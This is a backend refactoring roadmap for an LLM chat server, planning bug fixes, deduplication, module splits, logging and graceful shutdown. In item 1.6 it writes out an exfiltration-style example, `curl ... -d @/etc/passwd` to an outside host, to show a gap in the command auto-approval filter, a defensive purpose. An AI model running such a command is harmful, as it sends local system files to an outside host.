# Backend Refactoring Roadmap

**Date**: 2026-03-16
**Scope**: Full backend audit remediation — bug fixes, dead code removal, monolith decomposition, infrastructure improvements
**Approach**: Linear phases, each independently deployable. Pragmatic scope — speed over perfection.

---

## Audit Summary

Five parallel audit agents covered the entire backend (56 services, 14 routes, 25 tools, 4 configs, utils, schemas, entry point). Key findings:

- 2 critical bugs (systemPrompt regression, router INI crash config)
- 6 high-severity issues (timer leak, operator precedence, tool schema mismatches, SSH connection leak, chat handler duplication)
- 8 medium-severity issues (double-buffering bug, swallowed catches, fragile reconnect, half-built features)
- 5 dead code items, 9 duplication hotspots, 3 monoliths (1067, 943, 630 lines)
- ~134 unstructured `console.*` calls in production code (plus ~71 in benchmarks, which stay as-is), incomplete graceful shutdown

---

## Rollback Strategy

Each phase is committed as a single commit group. If a phase introduces regressions not caught by tests:
- `git revert <phase-commit>` to roll back the entire phase
- Phases are designed to be independently revertible — no phase modifies shared state that a later phase depends on at runtime

---

## Phase 1: Bug Fixes

**Goal**: Fix all known bugs. No behavioral regressions.

### 1.1 systemPrompt.ts — Restore CLI tool context injection
- Add `cliToolContext?: string` to `SystemPromptOpts` interface
- Add injection: `if (opts.cliToolContext) parts.push(opts.cliToolContext)` after memoryContext, before repomap
- Verify all `cliToolContext` tests pass in `systemPrompt.test.ts` (at least 4 test cases cover this)

### 1.2 modelPresets.ts — Fix router INI crash config
- In `generateRouterPresetIni()`, skip `spec-type` emission when `preset.nativeToolCalling === true`
- Same guard that `presetToArgs()` already uses

### 1.3 chatOrchestrator.ts — Fix timer leak
- Capture `setTimeout` ID in the `Promise.race` stall detection loop
- `clearTimeout(timerId)` after each successful `reader.read()`

### 1.4 chatOrchestrator.ts — Clarify allErrors logic + cache lookups
- Add explicit parentheses to the `allErrors` expression (line 706-710) to document intent. Current JS precedence produces `startsWithStderr || (isExitCode0 && lengthShort)` which treats any stderr as error-like. If this is intentional, parenthesize to make it obvious. If stderr lines should only count when combined with exit-code checks, restructure the boolean logic.
- Cache the `findLast` lookups — currently called 3 times for the same tool call ID per iteration

### 1.5 cliTools.ts — Add missing try/catch
- Wrap `await c.req.json()` in try/catch for the POST handler (~line 53) and PUT handler (~line 112)
- Return `c.json({ error: "Invalid JSON body" }, 400)` on failure — matching every other route's pattern

### 1.6 commandRisk.ts — Fix curl safe pattern
- The current regex only checks flags before the URL. A `curl -s https://example.com -d @/etc/passwd` would be auto-approved.
- Fix: scan the entire command string for write-capable flags (`-X`, `--data`, `-d`, `-F`, `--upload-file`) regardless of position. If any are present, do not auto-approve. Approach: add a separate rejection regex that runs on the full command before the safe-pattern match.

### 1.7 Tool definition/implementation sync (5 tools)
- `internet_search`: Add `pageno`, `time_range`, `language` to schema
- `search_code`: Add `glob`, `word_match`, `fixed_string`, `multiline`, `context_lines`
- `find_files`: Add `glob_mode`, `type`, `max_depth`
- `read_terminal`: Remove `last_n_commands` from schema (unimplemented)
- `discover_tools`: Import `SYSTEM_INFO_TOOLS` and `LLAMA_UPDATE_TOOLS` groups

### 1.8 conversations.ts — Fix awaited "best-effort" archiver
- `archiveConversation(id, conv?.title)` on line 85 is `await`ed despite the comment saying "best-effort, never blocks deletion"
- If MindBase is slow or unreachable, the DELETE response hangs
- Fix: remove `await`, make fire-and-forget: `archiveConversation(id, conv?.title).catch(() => {})`

### 1.9 terminalHandler.ts — Fix drain timer leak
- Line 83: backpressure drain timer `setTimeout(() => { buffered = 0; paused = false; }, 50)` is created without storing its ID
- `handleTerminalClose()` clears `timers.detect` and `timers.probe` but NOT the drain timer
- Fix: store the drain timer ID in the `timers` object and clear it in `handleTerminalClose()`

**Verification**: `cd server && bun test` — all tests pass. Additionally, manual verification for items without test coverage:
- 1.3 (timer leak): Run a long streaming response, verify no `unhandled promise rejection` warnings in console
- 1.6 (curl pattern): Verify `getRiskTier('exec_command', { command: 'curl -s https://x.com -d @foo' })` returns `"execute"`, not `"read"`
- 1.8 (archiver): Verify DELETE `/api/conversations/:id` returns immediately even if MindBase is unreachable

---

## Phase 2: Dead Code Removal + Deduplication

**Goal**: Remove ~200 lines of dead code, consolidate 8 duplication hotspots into shared utilities, eliminate `z.any()` from all schemas.

### 2.1 Remove dead code

**Before each deletion, grep for all references to confirm no production imports exist.**

- Delete `sandbox.ts:runSandboxed` function (keep `runAsUser`)
- Delete `osc133Parser.ts` + its test file
- Remove `searchService.ts:apiKey` field
- Remove `memoryExtractor.ts:DECISION` from `VALID_CATEGORIES`
- Remove `cliToolLayer.ts:_parseMcp2cliToolList` export and update `cliToolLayer.test.ts` if it references it

### 2.2 Shared Zod schemas
- Create `server/src/schemas/chatHistory.ts` with `chatHistorySchema` and `toolCallsSchema`
- Properly type `tool_calls` (replace `z.any()`)
- Update `chat.ts` (both handlers), `system.ts`

### 2.3 Shared findBinaryInPath() utility
- Create `server/src/utils/findBinary.ts`
- `async function findBinaryInPath(names: string[]): Promise<string | null>`
- Update `findFiles.ts`, `searchCodeStructural.ts`, `listSymbols.ts`

### 2.4 Shared ANSI constants
- Create `server/src/utils/ansi.ts` — export DIM, CYAN, RED, YELLOW, RESET
- Update `execCommand.ts`, `batchCommands.ts`, `toolExecutor.ts`

### 2.5 Shared extractMcpText() utility
- Create `server/src/utils/mcpHelpers.ts`
- Update `webScrape.ts`, `webCrawl.ts`, `webSearch.ts`, `internetSearch.ts`, `toolExecutor.ts`

### 2.6 Unify path validation
- Update `readFile.ts` and `writeFile.ts` to use `validatePath()` from `pathGuard.ts`
- Extend `pathGuard.ts` for the nonexistent-file case in `writeFile.ts`

### 2.7 Shared SSH remote path validation
- Extract `validateRemotePath()` from `sshReadFile.ts` and `sshWriteFile.ts`
- Add to `pathGuard.ts` or new `server/src/utils/sshPathGuard.ts`

### 2.8 Migrate embedding + summarizer to RemoteServiceClient
- Refactor `embeddingService.ts` and `summarizerService.ts` to extend `RemoteServiceClient`
- Bump summarizer timeout from 5s to 15-20s

### 2.9 Verify chat handler dedup completeness
- Both `/chat` and `/chat/upload` already delegate to `prepareOrchestration()` + `orchestrateChat()`. The remaining differences (JSON vs FormData parsing, file validation, base64 encoding) are inherently route-specific.
- Verify this is complete — if the only remaining duplication is the inline Zod schema (fixed by 2.2), mark done. If meaningful shared logic still exists, extract a helper.

**Verification**: `cd server && bun test` — all tests pass. Grep confirms no remaining `z.any()` in schemas.

---

## Phase 3: Monolith Decomposition

**Goal**: Break the 3 largest files into focused modules with clean interfaces.

### 3.1 chatOrchestrator.ts (1067 -> ~400 + 3 modules)

**Extract `server/src/services/streamRound.ts`** (~300 lines)
- The `while(true)` SSE read loop
- Owns stall detection, chunk processing, content accumulation
- Exports: `streamRound(reader, interceptor, opts) -> StreamRoundResult`
- Result: accumulated content, tool calls, usage stats, abort flag

**Extract `server/src/services/stuckDetector.ts`** (~80 lines)
- Stuck/loop detection: consecutive read_terminal, consecutive errors, repeated calls
- Class: `recordToolCall(tc)`, `isStuck() -> { stuck: boolean, reason: string }`

**Extract `server/src/services/orchestrationPrep.ts`** (~200 lines)
- Pre-orchestration setup block (~190 lines currently at the bottom of `orchestrateChat`): context assembly, tool selection, message trimming, repomap injection
- Also includes helper functions like `isConnectionError`, `estimateFallbackUsage`, `finalizeStream`, `waitForModelReady` (~80 lines, currently lines 86-166) that are pure utilities
- Returns typed `OrchestrationContext` consumed by main loop

**Interface sketches** (directional, not final):
```typescript
interface StreamRoundResult {
  content: string;
  toolCalls: ToolCall[];
  usage: { promptTokens: number; completionTokens: number };
  aborted: boolean;
  stallDetected: boolean;
}

interface OrchestrationContext {
  messages: ChatMessage[];
  tools: ToolDefinition[];
  systemPrompt: string;
  samplingParams: SamplingParams;
  repomap?: string;
  tokenBudget: number;
}
```

**Remaining chatOrchestrator.ts** (~400 lines)
- `orchestrateChat()` main loop calling extracted modules
- Remote-to-local fallback, telemetry, memory extraction dispatch

### 3.2 llamaManager.ts (943 -> ~450 + 2 modules)

**Extract `server/src/services/llamaHealthMonitor.ts`** (~200 lines)
- Health check interval management, `/health` and `/props` polling
- Class: `HealthMonitor` with `start()`, `stop()`, `restart(interval)`, `checkNow()`
- Emits status changes that llamaManager listens to

**Extract `server/src/services/portGuard.ts`** (~100 lines)
- Port availability checking and stale process killing
- Exports: `ensurePortFree(port)`, `findProcessOnPort(port)`

**Remaining llamaManager.ts** (~450 lines)
- Process lifecycle: start/stop/destroy/detach/swap
- Uses HealthMonitor and PortGuard as dependencies
- Router mode, output piping

**Also**: Of the 15 empty catch blocks, ~7 are deliberate process-kill catches (already have `/* already dead */` style comments — leave as-is). The remaining ~8 unexplained empty catches should get debug-level logging via the new logger (Phase 4) or explicit `/* expected: <reason> */` comments.

**Layering fix**: `memoryGraphService.ts` currently imports `llamaManager` to get the active preset's context budget — a visualization service reaching into process management. After decomposition, the route handler should pass the budget as a parameter instead of memoryGraphService importing llamaManager directly.

### 3.3 cliToolLayer.ts (630 -> ~500, encapsulated)

No file split — internal cleanup:
- Replace 4 module-level `let` variables with `CliToolState` object
- Add TTL caching to `loadSources()` and `loadAccessLevels()`
- Remove dead `parseMcp2cliToolList` (already done in Phase 2)

**Verification**: `cd server && bun test` — all tests pass. No file exceeds ~500 lines. Each extracted module has a single responsibility.

### 3.4 ikLlamaUpdater.ts (712 lines) — Deferred

`ikLlamaUpdater.ts` at 712 lines qualifies as a monolith by this spec's threshold, mixing version metadata I/O, AVX detection, GitHub API interaction, binary asset matching, installation, and rollback. However, it has a well-structured state machine and is safety-critical (binary management with mutex guards and multi-level rollback). Decomposition risk outweighs benefit without dedicated test coverage. **Explicitly deferred** — revisit when test coverage is added.

**Verification**: `cd server && bun test` — all tests pass. No file exceeds ~500 lines (except the explicitly deferred ikLlamaUpdater). Each extracted module has a single responsibility. **Smoke test**: start the server, send a chat request that triggers tool calling, verify the full round-trip works (streaming response + tool execution + follow-up).

---

## Phase 4: Logging + Graceful Shutdown

**Goal**: Structured logging with levels. Clean shutdown that awaits async cleanup and closes all handles.

### 4.1 Structured logger
- Create `server/src/utils/logger.ts` — 50-80 line thin wrapper
- Log levels: `debug`, `info`, `warn`, `error` (controlled by `LOG_LEVEL` env var, default `info`)
- JSON output mode: `LOG_FORMAT=json` for production
- Conversation ID propagation: optional `convId` parameter
- Preserves existing `[tag]` prefix convention
- Migrate ~134 `console.*` calls in production code (benchmark files use `console.log` for CLI output and should NOT be migrated)
- Start with core path (chatOrchestrator, llmService, streamInterceptor, toolExecutor), then routes, then supporting services

### 4.2 Graceful shutdown fixes
In `index.ts:shutdown()`:
- Move `process.exit(0)` to AFTER all awaited cleanup (currently it runs synchronously after fire-and-forget `.catch()` calls)
- `await` async cleanup (`sshManager.disconnectAll()`, `mcpClient.disconnectAll()`)
- Add `server.stop()` to close Bun HTTP server (accessible — `server` is module-scoped alongside `shutdown`)
- Add 5s hard deadline (`setTimeout(() => process.exit(1), 5000).unref()`) so shutdown doesn't hang if any cleanup blocks. The `.unref()` ensures the timer doesn't keep the event loop alive if cleanup finishes early.
- Call all three from `shutdown()`

New cleanup functions:
- `resourceCollector.destroy()` — disconnect melmbox SSH singleton
- `toolResultStore.close()` — close SQLite database handle
- `browserService.destroy()` — close Puppeteer if open
- Call all three from `shutdown()`

### 4.3 Singleton cleanup for hot-reload
- Add `destroy()` to singletons lacking cleanup: `sudoCache`, `repomapService`, `screenshotManager`
- In dev mode, hook into Bun module re-evaluation for cleanup
- Only where resource leaks happen (timers, file handles, connections) — pure in-memory caches can be abandoned

**Verification**: `cd server && bun test` — all tests pass. Server starts and stops cleanly. `LOG_LEVEL=debug bun run dev:server` shows debug output. `LOG_FORMAT=json bun run dev:server` shows JSON lines.

---

## Out of Scope (Deferred)

These were identified in the audit but deliberately excluded for pragmatic scope:

- **Test coverage for chatOrchestrator, llamaManager, resourceCollector** — large effort, deferred to a later session
- **OpenAPI spec generation** — nice-to-have, not blocking anything
- **Rate limiting** — single-user app behind auth token, low risk
- **`as any` type assertions** — 13 total in production code. 8 are WebSocket dispatch in `index.ts` (structurally sound, checked by channel), 2 are property smuggling in `terminalHandler.ts`, others are isolated. All work correctly; cleanup is cosmetic.
- **memoryExtractor LLM-based extraction** — half-built feature, but the regex approach works for now
- **Hardcoded LAN IPs** — env var overrides exist, the defaults are correct for the current deployment
- **In-memory conversation store persistence** — by design (client-first with IndexedDB)
- **Approval handler reconnection race** — if a client reconnects to a new WebSocket while old approvals are pending, the old socket close auto-denies them. Low severity for single-user app; 300s timeout cleans up eventually.
- **ikLlamaUpdater decomposition** — 712-line monolith with well-structured state machine. Deferred until test coverage exists (see Phase 3.4).

---

## Dependencies Between Phases

```
Phase 1 (bugs) ──> Phase 2 (cleanup) ──> Phase 3 (decomposition) ──> Phase 4 (infra)
```

Each phase depends on the previous one being complete and passing tests. Within each phase, items can be done in any order. Phase 3 specifically depends on:
- Phase 1.3 and 1.4 (chatOrchestrator bug fixes) must land before 3.1 (decomposition)
- Phase 2.2 (shared Zod schemas) should land before Phase 3 starts (reduces import surface in routes)

---

## Estimated Scope

| Phase | Items | Estimated Effort |
|-------|-------|-----------------|
| Phase 1: Bug Fixes | 9 | 2-4 hours |
| Phase 2: Dead Code + Dedup | 9 | 3-3.5 hours |
| Phase 3: Monolith Decomposition | 3 modules + 1 deferred | 4-6 hours |
| Phase 4: Logging + Shutdown | 3 | 3-4 hours |
| **Total** | **24 items** | **12-17.5 hours** |
